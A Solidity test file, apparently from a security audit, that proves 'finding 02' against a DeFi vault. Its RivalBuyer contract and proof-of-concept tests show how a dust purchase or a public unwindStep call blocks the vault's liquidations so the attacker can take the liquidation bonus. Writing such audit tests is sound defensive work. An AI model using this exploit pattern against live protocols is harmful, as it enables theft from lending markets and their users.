// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {MarketParams} from "@morpho-blue/interfaces/IMorpho.sol";
import {IPoolManager} from "@uniswap/v4-core/src/interfaces/IPoolManager.sol";
import {TickMath} from "@uniswap/v4-core/src/libraries/TickMath.sol";
import {PoolKey} from "@uniswap/v4-core/src/types/PoolKey.sol";
import {PoolSwapTest} from "@uniswap/v4-core/src/test/PoolSwapTest.sol";

import {ISeiz3Vault} from "../../src/interfaces/ISeiz3Vault.sol";
import {Units} from "../../src/libs/Units.sol";
import {Seiz3VaultRemote} from "../../src/remote/Seiz3VaultRemote.sol";
import {RemoteBase} from "./RemoteBase.sol";

/// @notice The attacker: a buyer on the vault's pool who also liquidates on Morpho for itself.
contract RivalBuyer {
    Seiz3VaultRemote internal immutable vault;
    PoolSwapTest internal immutable router;
    bool internal immutable zeroForOne; // USDC → NVDAx
    PoolKey internal key;

    constructor(Seiz3VaultRemote vault_, PoolSwapTest router_, PoolKey memory key_) {
        vault = vault_;
        router = router_;
        key = key_;
        zeroForOne = !vault_.nvdaxIsCurrency0();
        vault_.usdc().approve(address(router_), type(uint256).max);
        vault_.usdc().approve(address(vault_.morpho()), type(uint256).max);
    }

    /// @notice Buy exactly `nvdaxOut` on the vault's pool.
    function buy(uint256 nvdaxOut) public {
        router.swap(
            key,
            IPoolManager.SwapParams({
                zeroForOne: zeroForOne,
                amountSpecified: int256(nvdaxOut),
                sqrtPriceLimitX96: zeroForOne ? TickMath.MIN_SQRT_PRICE + 1 : TickMath.MAX_SQRT_PRICE - 1
            }),
            PoolSwapTest.TestSettings({takeClaims: false, settleUsingBurn: false}),
            ""
        );
    }

    /// @notice Confirm the last buy-back and queue the next one, in one transaction.
    function syncAndBuy(uint256 nvdaxOut) external {
        vault.syncHedge();
        buy(nvdaxOut);
    }

    /// @notice Take the position the vault wanted, straight from Morpho.
    function liquidate(MarketParams calldata market, address borrower, uint256 seized)
        external
        returns (uint256 repaid)
    {
        (, repaid) = vault.morpho().liquidate(market, borrower, seized, 0, "");
    }
}

/// @notice Audit finding 02: every pending hedge blocks the vault's next liquidation, and anyone can make one pending
///         by buying a dust amount of the vault's stock through the pool's hook.
/// @dev Each test starts with the vault Idle, 40 NVDA of hedged stock on hand and a second borrower under water.
contract LiquidateDuringBuyBackTest is RemoteBase {
    uint256 internal constant DUST = 1e15; // one Core size unit: 0.001 NVDA, about $0.20

    address internal borrower2 = makeAddr("borrower2");
    RivalBuyer internal rival;

    function setUp() public override {
        super.setUp();
        _openBorrower(borrower2, COLLATERAL, 7600);
        rival = new RivalBuyer(vault, swapRouter, key);
        usdc.mint(address(rival), 1_000_000e6);
        _takeAndHedge();
    }

    // ─── proof of concept: these pass on the vulnerable vault ─────────────

    function test_poc_dustPurchaseBlocksTheLiquidationAndTheBuyerTakesTheBonus() public {
        // control: with nothing pending, the vault can take this position
        uint256 clean = vm.snapshotState();
        _liquidateSecond();
        vm.revertToState(clean);

        uint256 spent = usdc.balanceOf(address(rival));
        rival.buy(DUST);
        spent -= usdc.balanceOf(address(rival));
        assertEq(nvdax.balanceOf(address(rival)), DUST);
        assertLt(spent, 0.2e6, "the block costs under 20 cents, and the buyer keeps the stock it paid for");
        (int64 delta,) = _pending();
        assertEq(delta, 1, "a buy-back of one size unit");

        _expectBlocked();

        uint256 repaid = rival.liquidate(market, borrower2, SEIZE);
        assertGt(Units.value(SEIZE, CRASH_PX) - repaid, 500e6, "the buyer walks off with the bonus");
    }

    /// @dev `syncHedge` is open to anyone, so no block ever shows the vault without a pending hedge.
    function test_poc_syncAndBuyInOneTransactionLeavesNoWindow() public {
        rival.buy(DUST);
        for (uint256 i; i < 10; ++i) {
            _expectBlocked();
            _relay(); // the buy-back is filled and acknowledged: a sync would leave the vault Idle
            _expectBlocked();
            rival.syncAndBuy(DUST);
        }
        _expectBlocked();
    }

    /// @dev No purchase needed: `unwindStep` is open to anyone too, and queues the same kind of buy-back.
    function test_poc_unwindStepBlocksTheLiquidation() public {
        _alignPool(CRASH_PX);
        vm.prank(address(rival));
        vault.unwindStep();
        _expectBlocked();
    }

    // ─── helpers ──────────────────────────────────────────────────────────

    function _liquidateSecond() internal {
        vm.prank(keeper);
        vault.liquidate(market, borrower2, SEIZE);
    }

    function _expectBlocked() internal {
        vm.prank(keeper);
        vm.expectRevert(ISeiz3Vault.HedgePending.selector);
        vault.liquidate(market, borrower2, SEIZE);
    }
}
